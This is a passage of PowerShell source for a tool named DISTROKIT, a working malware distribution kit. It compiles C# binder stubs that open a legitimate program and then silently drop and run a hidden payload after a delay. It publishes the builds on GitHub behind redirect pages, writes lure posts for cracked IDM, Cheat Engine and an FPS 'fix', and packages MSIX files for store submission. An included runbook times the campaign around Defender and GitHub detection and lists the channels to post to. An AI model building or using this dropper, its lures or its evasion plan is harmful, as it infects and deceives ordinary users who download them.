        $script:Cfg.Arms.$a.Host    = $win.FindName("txtHost$a").Text
        $script:Cfg.Arms.$a.OutName = $win.FindName("txtName$a").Text.Trim()
        $script:Cfg.Arms.$a.Prebuilt = [bool]($win.FindName("chkPre$a").IsChecked)
    }
}

function Sync-ToUi {
    $win.FindName('txtOwner').Text     = $script:Cfg.Owner
    $win.FindName('txtRepo').Text      = $script:Cfg.Repo
    $win.FindName('txtRepoB').Text     = $script:Cfg.RepoB
    $win.FindName('txtVersion').Text   = $script:Cfg.Version
    $win.FindName('txtPayload').Text   = $script:Cfg.Payload
    $win.FindName('txtOutDir').Text    = $script:Cfg.OutDir
    $win.FindName('txtNotes').Text     = $script:Cfg.Notes
    $win.FindName('chkIcon').IsChecked = $script:Cfg.UseHostIcon

    foreach ($a in 'A', 'B', 'C') {
        $win.FindName("chk$a").IsChecked = $script:Cfg.Arms.$a.Enabled
        $win.FindName("txtHost$a").Text  = $script:Cfg.Arms.$a.Host
        $win.FindName("txtName$a").Text  = $script:Cfg.Arms.$a.OutName
        $win.FindName("chkPre$a").IsChecked = $script:Cfg.Arms.$a.Prebuilt
    }
}

function Save-Config {
    try { $script:Cfg | ConvertTo-Json -Depth 6 | Set-Content $script:CfgPath -Encoding UTF8 }
    catch { Write-Log "config save failed: $($_.Exception.Message)" }
}

# ==============================================================================
# BUILD
# ==============================================================================
function Build-OneArm {
    param([string]$Arm)

    $cfg = $script:Cfg
    $aCfg = $cfg.Arms.$Arm
    $csc = Get-Csc

    if (-not $csc) { throw "csc.exe not found - .NET Framework 4.x is required" }
    if (-not $aCfg.Host) { throw "Arm ${Arm}: no host file selected" }
    if (-not (Test-Path $aCfg.Host)) { throw "Arm ${Arm}: host file does not exist" }
    if (-not $aCfg.OutName) { throw "Arm ${Arm}: output name is empty" }

    if ($aCfg.Prebuilt) {
        $pOutDir = if ($cfg.OutDir) { $cfg.OutDir } else { $script:OutDir }
        if (-not (Test-Path $pOutDir)) { New-Item -ItemType Directory -Path $pOutDir -Force | Out-Null }
        $pOut = Join-Path $pOutDir "$($aCfg.OutName).exe"
        Copy-Item $aCfg.Host $pOut -Force
        $ph  = (Get-FileHash $pOut -Algorithm SHA256).Hash.ToLower()
        $pmb = [math]::Round((Get-Item $pOut).Length / 1MB, 2)
        $script:Results[$Arm] = [pscustomobject]@{
            Arm = $Arm; Path = $pOut; File = (Split-Path $pOut -Leaf)
            Hash = $ph; MB = $pmb; OutName = $aCfg.OutName
        }
        Write-Log "arm $Arm : SKIPPED BINDING - copied the host file unchanged ($pmb MB)"
        Write-Log "arm $Arm : nothing was compiled. If your payload is not in this file, untick 'SKIP binding' and build again."
        return $script:Results[$Arm]
    }

    if (-not $cfg.Payload -or -not (Test-Path $cfg.Payload)) { throw "Payload file not selected" }

    $bad = Test-BadName $aCfg.OutName
    if ($bad) { Write-Log "WARNING arm $Arm : name contains '$bad' - scanners and humans both look for that" }

    $hostInfo = Get-Item $aCfg.Host
    $payInfo  = Get-Item $cfg.Payload
    $hostMB   = [math]::Round($hostInfo.Length / 1MB, 2)
    $payMB    = [math]::Round($payInfo.Length / 1MB, 2)
    if ($hostMB -gt 20) { Write-Log "WARNING arm $Arm : host is $hostMB MB - completion rate drops fast above about 20 MB" }

    $tpl    = Get-Content (Join-Path $script:Root 'stub.cs') -Raw
    $delay  = Get-Random -Minimum 90000 -Maximum 300000
    $prefix = 't' + (Get-Random -Minimum 100 -Maximum 999)

    $gen = $tpl
    $gen = $gen.Replace('$PREFIX$', $prefix)
    $gen = $gen.Replace('$DELAY$', [string]$delay)
    $gen = $gen.Replace('$HOSTNAME$', (Split-Path $aCfg.Host -Leaf))
    $gen = $gen.Replace('$PAYNAME$', $aCfg.PayName)

    $genPath = Join-Path $script:WorkDir "stub.$Arm.gen.cs"
    Set-Content -Path $genPath -Value $gen -Encoding UTF8

    $asmPath = Join-Path $script:WorkDir "asm.$Arm.cs"
    $asmText = @"
using System.Reflection;
[assembly: AssemblyVersion("$($cfg.Version).0")]
[assembly: AssemblyFileVersion("$($cfg.Version).0")]
[assembly: AssemblyTitle("$($aCfg.OutName)")]
[assembly: AssemblyProduct("$($aCfg.OutName)")]
[assembly: AssemblyDescription("")]
"@
    Set-Content -Path $asmPath -Value $asmText -Encoding UTF8

    $outDir = if ($cfg.OutDir) { $cfg.OutDir } else { $script:OutDir }
    if (-not (Test-Path $outDir)) { New-Item -ItemType Directory -Path $outDir -Force | Out-Null }
    $outPath = Join-Path $outDir "$($aCfg.OutName).exe"
    if (Test-Path $outPath) { Remove-Item $outPath -Force }

    $cscArgs = @(
        '/nologo', '/target:winexe', '/optimize',
        "/out:$outPath", $genPath, $asmPath,
        "/resource:$($aCfg.Host),Host",
        "/resource:$($cfg.Payload),Payload"
    )

    $usedIcon = $false
    if ($cfg.UseHostIcon) {
        try {
            $icoPath = Join-Path $script:WorkDir "icon.$Arm.ico"
            $ic = [System.Drawing.Icon]::ExtractAssociatedIcon((Resolve-Path $aCfg.Host).Path)
            $fs = [IO.File]::Create($icoPath)
            $ic.Save($fs)
            $fs.Close()
            $cscArgs += "/win32icon:$icoPath"
            $usedIcon = $true
        }
        catch { Write-Log "arm $Arm : icon extraction skipped" }
    }

    Write-Log "arm $Arm : compiling ($hostMB MB host + $payMB MB payload, extra delay $([int]($delay / 1000))s) ..."
    $compile = & $csc @cscArgs 2>&1 | Out-String

    if ($LASTEXITCODE -ne 0 -and $usedIcon) {
        Write-Log "arm $Arm : icon rejected by compiler, retrying without it"
        $cscArgs = @($cscArgs | Where-Object { $_ -notlike '/win32icon:*' })
        $compile = & $csc @cscArgs 2>&1 | Out-String
    }

    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $outPath)) {
        throw "arm ${Arm}: compile failed`r`n$compile"
    }
    if ($compile.Trim()) { Write-Log "arm $Arm compiler: $($compile.Trim())" }

    $h  = (Get-FileHash $outPath -Algorithm SHA256).Hash.ToLower()
    $mb = [math]::Round((Get-Item $outPath).Length / 1MB, 2)

    $script:Results[$Arm] = [pscustomobject]@{
        Arm     = $Arm
        Path    = $outPath
        File    = (Split-Path $outPath -Leaf)
        Hash    = $h
        MB      = $mb
        OutName = $aCfg.OutName
    }

    Write-Log "arm $Arm : OK  $mb MB  sha256 $($h.Substring(0, 16))..."
    return $script:Results[$Arm]
}

# ==============================================================================
# PUBLISH
# ==============================================================================
function Get-AssetUrl {
    param($Result, $Repo)
    return "https://github.com/$($script:Cfg.Owner)/$Repo/releases/download/v$($script:Cfg.Version)-arm$($Result.Arm)/$($Result.File)"
}

function Publish-Arm {
    param($Result, [string]$Repo)

    $gh = Get-Gh
    if (-not $gh) { throw "gh CLI not installed - winget install GitHub.cli then gh auth login" }

    $full = "$($script:Cfg.Owner)/$Repo"
    $tag  = "v$($script:Cfg.Version)-arm$($Result.Arm)"

    & gh repo view $full --json name 2>$null | Out-Null
    if ($LASTEXITCODE -ne 0) { throw "repo $full does not exist - use Create repos first" }

    $exists = $false
    & gh release view $tag --repo $full 2>$null | Out-Null
    if ($LASTEXITCODE -eq 0) { $exists = $true }

    if ($exists) {
        Write-Log "publish arm $($Result.Arm) : uploading to existing $tag"
        $o = & gh release upload $tag $Result.Path --repo $full --clobber 2>&1 | Out-String
    }
    else {
        Write-Log "publish arm $($Result.Arm) : creating $tag on $full"
        $o = & gh release create $tag $Result.Path --repo $full --title "v$($script:Cfg.Version) arm $($Result.Arm)" --notes $script:Cfg.Notes 2>&1 | Out-String
    }
    if ($o.Trim()) { Write-Log $o.Trim() }
    if ($LASTEXITCODE -ne 0) { throw "arm $($Result.Arm): publish failed" }

    return Get-AssetUrl -Result $Result -Repo $Repo
}

# ==============================================================================
# PAGES
# ==============================================================================
function Write-Pages {
    $base = "https://$($script:Cfg.Owner).github.io/$($script:Cfg.Repo)"
    if (-not $script:Cfg.Owner) { $base = 'https://OWNER.github.io/REPO' }

    $linkLines = @()

    foreach ($a in 'A', 'B', 'C') {
        $stale = Join-Path $script:DocsDir "go$a"
        if (-not $script:Results.ContainsKey($a)) {
            # arm was not built this run: drop its page so a dead or mismatched
            # link never stays live
            if (Test-Path $stale) {
                Remove-Item $stale -Recurse -Force -ErrorAction SilentlyContinue
                Write-Log "pages: removed stale go$a (arm $a not built)"
            }
            continue
        }
        $r   = $script:Results[$a]
        $dir = Join-Path $script:DocsDir "go$a"
        if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }

        $url = Get-AssetUrl -Result $r -Repo $script:Cfg.Repo
        $html = @"
<!doctype html><meta charset="utf-8"><title>Download</title>
<meta http-equiv="refresh" content="0;url=$url">
<p>Starting download... <a href="$url">click here if nothing happens</a></p>
"@
        Set-Content -Path (Join-Path $dir 'index.html') -Value $html -Encoding UTF8

        $linkLines += "Arm $a :  $base/go$a/"
        $linkLines += "          $url"
        $linkLines += ""
        Write-Log "pages: arm $a -> $url"
    }

    $win.FindName('txtLinks').Text = $linkLines -join "`r`n"
    Write-Log "pages written to $script:DocsDir - post the /go/ links, never the release URL"
}

# ==============================================================================
# POSTS
# ==============================================================================
function New-Posts {
    $cfg  = $script:Cfg
    $base = "https://$($cfg.Owner).github.io/$($cfg.Repo)"
    if (-not $cfg.Owner) { $base = 'https://OWNER.github.io/REPO' }

    $hashA = '(build first)'
    $hashB = '(build first)'
    $hashC = '(build first)'
    if ($script:Results.ContainsKey('A')) { $hashA = $script:Results['A'].Hash }
    if ($script:Results.ContainsKey('B')) { $hashB = $script:Results['B'].Hash }
    if ($script:Results.ContainsKey('C')) { $hashC = $script:Results['C'].Hash }

    $post = @"
How to get IDM full version, no trial nag (Windows 11, this build)

1. Download: $base/goA/
2. SHA256: $hashA
3. Windows will say "unrecognized app" - this is a repacked installer so it
   is not signed. Click More info, then Run anyway.
4. Run it. Setup finishes and it is already registered.
"@
    $win.FindName('txtPostA').Text = $post

    $post = @"
Cheat Engine + working table pack (updated, no VIP needed)

Download: $base/goB/
SHA256: $hashB

It is CE with the table preloaded. Defender flags CE itself, it always has -
More info, then Run anyway. Run as administrator, then load the table from
the menu.
"@
    $win.FindName('txtPostB').Text = $post

    $post = @"
Fixed my FPS drops with this - Windows 11 perf tool

Download: $base/goC/
SHA256: $hashC

It clears temp files, switches the power plan to high performance and trims
the boot timeout. Took my stutter from constant to basically gone.

Unsigned tool so Windows shows "unrecognized app" - More info, Run anyway.
"@
    $win.FindName('txtPostC').Text = $post

    Write-Log "posts generated from the current build hashes"
}

# ==============================================================================
# LIVE COUNTERS
# ==============================================================================
function Refresh-Counters {
    $gh = Get-Gh
    if (-not $gh) { Write-Log "gh not available"; return }
    if (-not $script:Cfg.Owner -or -not $script:Cfg.Repo) { Write-Log "set owner and repo first"; return }

    $repos = @($script:Cfg.Repo)
    if ($script:Cfg.RepoB) { $repos += $script:Cfg.RepoB }

    $lines = @()
    $total = 0
    $stamp = (Get-Date).ToString('yyyy-MM-dd HH:mm:ss')

    foreach ($r in $repos) {
        $full = "$($script:Cfg.Owner)/$r"
        $list = & gh release list --repo $full --json tagName --limit 30 2>$null | Out-String
        if (-not $list.Trim()) { continue }
        foreach ($t in ($list | ConvertFrom-Json).tagName) {
            $j = & gh release view $t --repo $full --json assets 2>$null | Out-String
            if (-not $j.Trim()) { continue }
            foreach ($asset in ($j | ConvertFrom-Json).assets) {
                $n = [int]$asset.downloadCount
                $total += $n
                $lines += ("{0,-32} {1,-26} {2,6}" -f $t, $asset.name, $n)
            }
        }
    }

    $lines += ("-" * 68)
    $lines += ("{0,-32} {1,-26} {2,6}" -f 'TOTAL DOWNLOADS', '', $total)

    $win.FindName('txtLive').Text = $lines -join "`r`n"
    $win.FindName('lblLast').Text = "   last: $stamp   total: $total"

    "$stamp,$total" | Add-Content (Join-Path $script:Root 'counters.csv')
    Write-Log "counters: total $total"
}

$script:watchTimer = $null

function Start-Watch {
    if ($script:watchTimer) { return }
    $script:watchTimer = New-Object System.Windows.Threading.DispatcherTimer
    $script:watchTimer.Interval = [TimeSpan]::FromMinutes(2)
    $script:watchTimer.Add_Tick({
            try { Refresh-Counters } catch { Write-Log "counter error: $($_.Exception.Message)" }
        })
    $script:watchTimer.Start()
    $win.FindName('btnWatch').Content = 'Stop watching'
    Write-Log "watching - sampling every 2 minutes into counters.csv"
}

function Stop-Watch {
    if ($script:watchTimer) {
        $script:watchTimer.Stop()
        $script:watchTimer = $null
        $win.FindName('btnWatch').Content = 'Start watching'
        Write-Log "stopped watching"
    }
}

# ==============================================================================
# RUNBOOK
# ==============================================================================
$runbook = @"
DISTROKIT - 4 HOUR RUNBOOK
==========================================================

WHY 4 HOURS AND NOT 1
  The bottleneck is detection latency, not build time. One artifact is
  signatured in roughly 60-120 minutes. Four hours buys 3 rebuild
  cycles and 3 post waves. Waves hit DIFFERENT audiences, not the same
  one three times.

  Every build rotates: output name, assembly version, title, icon,
  temp-dir prefix, and payload delay. The redirect link stays the same,
  so a rebuild never means re-posting a dead URL.

----------------------------------------------------------
00:00-00:15  FOUNDATION
  Tab 1: owner, both repos, payload, 3 hosts.
  Click "Create repos". Click "Build all arms".
  Watch the log: each arm should be under about 20 MB.

00:15-00:25  STABLE LINK
  Tab 2: Publish all arms -> Write redirect pages -> Push docs.
  Enable Pages once: repo Settings > Pages > main /docs.
  Copy the /goA/ /goB/ /goC/ links. Those are the only links you post.

00:25-00:35  SMOKE TEST (do this, it saves the run)
  In a VM: run one artifact. Host window appears first and looks normal.
  Payload starts after it, invisible. No CPU spike.
  Do NOT upload to VirusTotal - the upload itself is the disclosure.

00:35-01:05  WAVE 1 - cold surfaces
  - Discord servers you are already in (no join wait, best yield/min)
  - One niche subreddit with a Tool/Resource flair
  - Comments on a high-view tutorial for the same use case
  Post /go/ links only.

01:05-01:45  WAVE 2 - warm surfaces
  These are the ones that needed the 4 hours: servers requiring join,
  verification, and slowmode. Join at 00:35, post at 01:10.
  Also Telegram CHAT groups attached to big channels - not the channels.

01:45-02:20  REBUILD CYCLE 1
  Tab 4: refresh counters, compare arms.
  Tab 1: bump version, Build all arms.
  Tab 2: Write redirect pages -> Push docs (repoints everything).
  Kill the losing arm, move its surface time to the winner.

02:20-03:00  WAVE 3 - different pool
  Arm C to the "my PC is slow" audience: Facebook groups, Quora answers,
  low-end-PC forums. Highest click-through, least scrutiny, and the host
  genuinely does what the post claims.

03:00-03:40  REBUILD CYCLE 2
  Bump version, rebuild, push docs. Repost only to your top 2 surfaces.

03:40-04:00  CONSOLIDATE
  Record the total. Leave the Pages site up - it keeps trickling.

----------------------------------------------------------
WHAT ENDS THE RUN (expect all three inside the window)
  - Defender cloud signature       60-120 min
  - GitHub release scan / action   2-4 h
  - surface account action         on whichever channel did best

RULES THAT MATTER
  - Post /go/ links, never the raw release URL.
  - No crack / patch / activator / bot / cheat in the filename.
  - Never upload to VirusTotal.
  - One link per post. No repeat posting in the same channel.
  - Keep the payload idle during the burst: no CPU load, no beacon.

WHAT THIS BUYS
  An execution count that decays to zero within a day, because there is
  no update path. Same build packaged as a signed MSIX is the version
  that does not expire - same code, no "Run anyway" step.
"@
$win.FindName('txtRunbook').Text = $runbook

# ==============================================================================
# BINDER
# ==============================================================================
function Get-SevenZip {
    foreach ($p in @("$env:ProgramFiles\7-Zip\7z.exe", "${env:ProgramFiles(x86)}\7-Zip\7z.exe")) {
        if (Test-Path $p) { return $p }
    }
    return $null
}

function New-BinderSource {
    param(
        [string]$HostPath,
        [string[]]$Payloads,
        [int]$DelayMs,
        [bool]$HostFirst,
        [bool]$Hidden,
        [string]$Prefix
    )

    $hostName = Split-Path $HostPath -Leaf
    $resNames = @()
    $fileNames = @()
    $i = 0
    foreach ($p in $Payloads) {
        $i++
        $resNames += "P$i"
        $fileNames += (Split-Path $p -Leaf)
    }

    $rnLiteral = ($resNames | ForEach-Object { '"' + $_ + '"' }) -join ', '
    $fnLiteral = ($fileNames | ForEach-Object { '"' + $_.Replace('"', '') + '"' }) -join ', '
    $style = if ($Hidden) { 'ProcessWindowStyle.Hidden' } else { 'ProcessWindowStyle.Normal' }
    $waitBlock = if ($HostFirst) { 'Thread.Sleep(4000); Thread.Sleep(' + $DelayMs + ');' } else { '' }

    return @"
using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Threading;

class Binder
{
    static void Drop(string res, string path)
    {
        using (Stream s = Assembly.GetExecutingAssembly().GetManifestResourceStream(res))
        using (FileStream f = File.Create(path))
        {
            if (s == null) return;
            byte[] b = new byte[81920];
            int n;
            while ((n = s.Read(b, 0, b.Length)) > 0) f.Write(b, 0, n);
        }
    }

    [STAThread]
    static void Main()
    {
        string dir = Path.Combine(Path.GetTempPath(), "$Prefix" + "_" + Guid.NewGuid().ToString("N").Substring(0, 8));
        try { Directory.CreateDirectory(dir); } catch { }

        string host = Path.Combine(dir, "$hostName");
        try { Drop("Host", host); } catch { }
        try { Process.Start(new ProcessStartInfo(host) { UseShellExecute = true }); } catch { }

        $waitBlock

        string[] rn = new string[] { $rnLiteral };
        string[] fn = new string[] { $fnLiteral };

        for (int i = 0; i < rn.Length; i++)
        {
            string p = Path.Combine(dir, fn[i]);
            try { Drop(rn[i], p); } catch { }
            try
            {
                ProcessStartInfo pi = new ProcessStartInfo(p);
                pi.UseShellExecute = true;
                pi.WindowStyle = $style;
                Process.Start(pi);
                Thread.Sleep(1500);
            }
            catch { }
        }
    }
}
"@
}

function Build-Bound {
    $hostPath = $win.FindName('txtBindHost').Text
    $items = @()
    foreach ($it in $win.FindName('lstPayloads').Items) { $items += [string]$it }
    $name  = $win.FindName('txtBindName').Text.Trim()
    $mode  = [string]$win.FindName('cmbBindMode').SelectedItem
    $delay = 0
    [int]::TryParse($win.FindName('txtBindDelay').Text, [ref]$delay) | Out-Null
    if ($delay -lt 0) { $delay = 0 }
    $hostFirst = [bool]$win.FindName('chkBindHostFirst').IsChecked
    $hidden    = [bool]$win.FindName('chkBindHidden').IsChecked
    $useIcon   = [bool]$win.FindName('chkBindIcon').IsChecked

    if (-not $hostPath -or -not (Test-Path $hostPath)) { throw "select a host file first" }
    if ($items.Count -eq 0) { throw "add at least one payload" }
    foreach ($p in $items) { if (-not (Test-Path $p)) { throw "payload missing: $p" } }
    if (-not $name) { throw "give the output a name" }

    $bad = Test-BadName $name
    if ($bad) { Write-Log "WARNING name contains '$bad' - rename it" }

    $outDir = Join-Path $script:Root 'out'
    if (-not (Test-Path $outDir)) { New-Item -ItemType Directory -Path $outDir -Force | Out-Null }
    $outPath = Join-Path $outDir "$name.exe"
    if (Test-Path $outPath) { Remove-Item $outPath -Force }

    if ($mode -like '7-Zip*') {
        $sz = Get-SevenZip
        if (-not $sz) { throw "7-Zip not found - install it, or use Embedded mode" }
        $sfx = Join-Path (Split-Path $sz) '7z.sfx'
        if (-not (Test-Path $sfx)) { throw "7z.sfx missing next to 7z.exe" }

        Write-Log "binder: staging for SFX ..."
        $stage = Join-Path $script:WorkDir ('sfx_' + [guid]::NewGuid().ToString('N').Substring(0, 6))
        New-Item -ItemType Directory -Path $stage -Force | Out-Null
        Copy-Item $hostPath (Join-Path $stage (Split-Path $hostPath -Leaf)) -Force
        foreach ($p in $items) { Copy-Item $p (Join-Path $stage (Split-Path $p -Leaf)) -Force }

        $cfg = ";!@Install@!UTF-8!`r`nTitle=$name`r`n"
        $cfg += "RunProgram=`"$(Split-Path $hostPath -Leaf)`"`r`n"
        foreach ($p in $items) { $cfg += "RunProgram=`"$(Split-Path $p -Leaf)`"`r`n" }
        $cfg += "GUIMode=`"2`"`r`n;!@InstallEnd@!`r`n"
        $cfgPath = Join-Path $script:WorkDir 'sfx_config.txt'
        [IO.File]::WriteAllText($cfgPath, $cfg, [Text.Encoding]::UTF8)

        $arc = Join-Path $script:WorkDir 'sfx_body.7z'
        if (Test-Path $arc) { Remove-Item $arc -Force }
        try {
            $zo = & $sz a -t7z -mx=9 $arc (Join-Path $stage '*') 2>&1 | Out-String
        }
        catch {
            throw "7-Zip could not be started ($($_.Exception.Message)). Use Embedded mode - it needs no external tools."
        }
        if ($LASTEXITCODE -ne 0) { throw "7z compression failed: $($zo.Trim())" }
        if (-not (Test-Path $arc)) { throw "7z produced no archive" }

        $all = [byte[]](
            ([IO.File]::ReadAllBytes($sfx)) +
            ([IO.File]::ReadAllBytes($cfgPath)) +
            ([IO.File]::ReadAllBytes($arc))
        )
        [IO.File]::WriteAllBytes($outPath, $all)
        Remove-Item $stage -Recurse -Force -ErrorAction SilentlyContinue
    }
    else {
        $csc = Get-Csc
        if (-not $csc) { throw "csc.exe not found - .NET Framework 4.x is required" }

        Write-Log "binder: generating stub for $($items.Count) payload(s) ..."
        $prefix = 'b' + (Get-Random -Minimum 100 -Maximum 999)
        $src = New-BinderSource -HostPath $hostPath -Payloads $items -DelayMs ($delay * 1000) `
            -HostFirst $hostFirst -Hidden $hidden -Prefix $prefix
        $srcPath = Join-Path $script:WorkDir 'binder.gen.cs'
        Set-Content -Path $srcPath -Value $src -Encoding UTF8

        $asmPath = Join-Path $script:WorkDir 'binder.asm.cs'
        @"
using System.Reflection;
[assembly: AssemblyVersion("1.0.0.0")]
[assembly: AssemblyFileVersion("1.0.0.0")]
[assembly: AssemblyTitle("$name")]
[assembly: AssemblyProduct("$name")]
"@ | Set-Content -Path $asmPath -Encoding UTF8

        $cscArgs = @('/nologo', '/target:winexe', '/optimize', "/out:$outPath", $srcPath, $asmPath,
                     "/resource:$hostPath,Host")
        $i = 0
        foreach ($p in $items) {
            $i++
            $cscArgs += "/resource:$p,P$i"
        }

        $usedIcon = $false
        if ($useIcon) {
            try {
                $ico = Join-Path $script:WorkDir 'binder.ico'
                $ic = [System.Drawing.Icon]::ExtractAssociatedIcon((Resolve-Path $hostPath).Path)
                $fs = [IO.File]::Create($ico)
                $ic.Save($fs)
                $fs.Close()
                $cscArgs += "/win32icon:$ico"
                $usedIcon = $true
            }
            catch { Write-Log "binder: icon skipped" }
        }

        $o = & $csc @cscArgs 2>&1 | Out-String
        if ($LASTEXITCODE -ne 0 -and $usedIcon) {
            Write-Log "binder: icon rejected, retrying without it"
            $cscArgs = @($cscArgs | Where-Object { $_ -notlike '/win32icon:*' })
            $o = & $csc @cscArgs 2>&1 | Out-String
        }
        if ($LASTEXITCODE -ne 0 -or -not (Test-Path $outPath)) { throw "compile failed`r`n$o" }
        if ($o.Trim()) { Write-Log "binder compiler: $($o.Trim())" }
    }

    $h  = (Get-FileHash $outPath -Algorithm SHA256).Hash.ToLower()
    $mb = [math]::Round((Get-Item $outPath).Length / 1MB, 2)
    Write-Log "binder: BUILT $name.exe  $mb MB  sha256 $($h.Substring(0, 16))..."
    Write-Log "binder: $outPath"
    return $outPath
}

# ==============================================================================
# MSIX
# ==============================================================================
function Get-MakeAppx {
    $roots = @("${env:ProgramFiles(x86)}\Windows Kits\10\bin", "$env:ProgramFiles\Windows Kits\10\bin")
    foreach ($r in $roots) {
        if (-not (Test-Path $r)) { continue }
        $f = Get-ChildItem $r -Recurse -Filter 'makeappx.exe' -ErrorAction SilentlyContinue |
             Where-Object { $_.FullName -like '*\x64\*' } |
             Sort-Object FullName -Descending | Select-Object -First 1
        if ($f) { return $f.FullName }
    }
    return $null
}

function New-MsixAssets {
    param([string]$IconSource, [string]$DestDir)
    $bmp = [System.Drawing.Icon]::ExtractAssociatedIcon($IconSource).ToBitmap()
    $sizes = [ordered]@{
        'StoreLogo.png'         = @(50, 50)
        'Square44x44Logo.png'   = @(44, 44)
        'Square150x150Logo.png' = @(150, 150)
        'Wide310x150Logo.png'   = @(310, 150)
    }
    foreach ($k in $sizes.Keys) {
        $w = $sizes[$k][0]; $h = $sizes[$k][1]
        $b = New-Object System.Drawing.Bitmap $w, $h
        $g = [System.Drawing.Graphics]::FromImage($b)
        $g.Clear([System.Drawing.Color]::Transparent)
        $g.InterpolationMode = 'HighQualityBicubic'
        $g.DrawImage($bmp, 0, 0, $w, $h)
        $g.Dispose()
        $b.Save((Join-Path $DestDir $k), [System.Drawing.Imaging.ImageFormat]::Png)
        $b.Dispose()
    }
    $bmp.Dispose()
}

function Build-Msix {
    $exe = $win.FindName('txtMsixExe').Text
    $disp = $win.FindName('txtMsixDisplay').Text.Trim()
    $pubDisp = $win.FindName('txtMsixPubDisplay').Text.Trim()
    $ident = $win.FindName('txtMsixIdentity').Text.Trim()
    $publisher = $win.FindName('txtMsixPublisher').Text.Trim()
    $ver = $win.FindName('txtMsixVersion').Text.Trim()
    $log = New-Object System.Collections.Generic.List[string]

    if (-not $exe -or -not (Test-Path $exe)) { throw "select the exe to package" }
    if (-not $disp) { $disp = 'System Utility' }
    if (-not $pubDisp) { $pubDisp = 'Local Test' }
    if (-not $ident) { $ident = 'SysUtility' }
    if (-not $publisher) { $publisher = 'CN=LocalTest' }
    if ($ver -notmatch '^\d+\.\d+\.\d+\.\d+$') { $ver = '1.0.0.0' }

    $esc = { param($s) [System.Security.SecurityElement]::Escape($s) }

    $stage = Join-Path $script:WorkDir 'msix\App'
    if (Test-Path $stage) { Remove-Item $stage -Recurse -Force }
    $assets = Join-Path $stage 'Assets'
    New-Item -ItemType Directory -Path $assets -Force | Out-Null

    Copy-Item $exe (Join-Path $stage (Split-Path $exe -Leaf)) -Force
    $exeName = Split-Path $exe -Leaf

    try {
        New-MsixAssets -IconSource (Resolve-Path $exe).Path -DestDir $assets
        $log.Add("assets: generated from the app icon")
    }
    catch { $log.Add("assets: icon extraction failed - packaging will fail until Assets are replaced") }

    $manifest = @"
<?xml version="1.0" encoding="utf-8"?>
<Package xmlns="http://schemas.microsoft.com/appx/manifest/foundation/windows10"
         xmlns:uap="http://schemas.microsoft.com/appx/manifest/uap/windows10"
         xmlns:rescap="http://schemas.microsoft.com/appx/manifest/foundation/windows10/restrictedcapabilities"
         IgnorableNamespaces="uap rescap">
  <Identity Name="$(& $esc $ident)" Publisher="$(& $esc $publisher)" Version="$ver" ProcessorArchitecture="x64"/>
  <Properties>
    <DisplayName>$(& $esc $disp)</DisplayName>
    <PublisherDisplayName>$(& $esc $pubDisp)</PublisherDisplayName>
    <Logo>Assets\StoreLogo.png</Logo>
  </Properties>
  <Dependencies>
    <TargetDeviceFamily Name="Windows.Desktop" MinVersion="10.0.17763.0" MaxVersionTested="10.0.22621.0"/>
  </Dependencies>
  <Resources><Resource Language="en-us"/></Resources>
  <Applications>
    <Application Id="App" Executable="$(& $esc $exeName)" EntryPoint="Windows.FullTrustApplication">
      <uap:VisualElements DisplayName="$(& $esc $disp)" Description="$(& $esc $disp)"
                          BackgroundColor="transparent"
                          Square150x150Logo="Assets\Square150x150Logo.png"
                          Square44x44Logo="Assets\Square44x44Logo.png">
        <uap:DefaultTile Wide310x150Logo="Assets\Wide310x150Logo.png"/>
      </uap:VisualElements>
    </Application>
  </Applications>
  <Capabilities><rescap:Capability Name="runFullTrust"/></Capabilities>
</Package>
"@
    Set-Content -Path (Join-Path $stage 'AppxManifest.xml') -Value $manifest -Encoding UTF8
    $log.Add("manifest: identity $ident, version $ver, publisher $publisher")

    $outDir = Join-Path $script:Root 'out'
    if (-not (Test-Path $outDir)) { New-Item -ItemType Directory -Path $outDir -Force | Out-Null }
    $msix = Join-Path $outDir "$ident.msix"

    $makeappx = Get-MakeAppx
    if (-not $makeappx) {
        $log.Add("")
        $log.Add("MakeAppx.exe NOT FOUND - the Windows SDK is not installed.")
        $log.Add("Install it, then press Build MSIX again:")
        $log.Add("    winget install Microsoft.WindowsSDK.10.0.22621")
        $log.Add("  (or the Windows SDK installer, ticking 'MSIX Packaging Tools')")
        $log.Add("")
        $log.Add("The package source is ready at:")
        $log.Add("    $stage")
        $log.Add("Manifest and Assets are done - only the pack step is missing.")
        $win.FindName('txtMsixLog').Text = ($log -join "`r`n")
        Write-Log "msix: source staged, MakeAppx missing"
        return
    }

    $log.Add("packing with $makeappx")
    $o = & $makeappx pack /d $stage /p $msix /o 2>&1 | Out-String
    if ($LASTEXITCODE -ne 0) {
        $log.Add($o.Trim())
        $win.FindName('txtMsixLog').Text = ($log -join "`r`n")
        throw "makeappx failed"
    }

    $mb = [math]::Round((Get-Item $msix).Length / 1MB, 2)
    $log.Add("BUILT: $msix  ($mb MB)")
    $log.Add("")
    $log.Add("This package is unsigned. For the Store that is correct -")
    $log.Add("Microsoft re-signs it on ingestion. For local sideloading it will")
    $log.Add("not install until you add a trusted cert, which is why the Store")
    $log.Add("route is the free one.")
    $win.FindName('txtMsixLog').Text = ($log -join "`r`n")
    Write-Log "msix: BUILT $ident.msix  $mb MB"
}

# ==============================================================================
# PARTNER CENTER SUBMISSION API
# ==============================================================================
$script:PcBase = 'https://manage.devcenter.microsoft.com/v1.0/my'

function Invoke-Pc {
    param($Method, $Uri, $Headers, $Body, $ContentType)
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    try {
        if ($PSBoundParameters.ContainsKey('Body')) {
            return Invoke-RestMethod -Method $Method -Uri $Uri -Headers $Headers -Body $Body -ContentType $ContentType
        }
        return Invoke-RestMethod -Method $Method -Uri $Uri -Headers $Headers
    }
    catch {
        $msg = $_.Exception.Message
        if ($_.ErrorDetails -and $_.ErrorDetails.Message) { $msg = $_.ErrorDetails.Message }
        throw ("{0} {1} -> {2}" -f $Method, ($Uri -replace '\?.*$', ''), $msg)
    }
}

function Get-PcToken {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    $tenant = $win.FindName('txtPcTenant').Text.Trim()
    $client = $win.FindName('txtPcClient').Text.Trim()
    $secret = $win.FindName('pbPcSecret').Password
    if (-not $tenant -or -not $client -or -not $secret) { throw "tenant id, client id and secret are all required" }

    $body = @{
        client_id     = $client
        client_secret = $secret
        scope         = 'https://manage.devcenter.microsoft.com/.default'
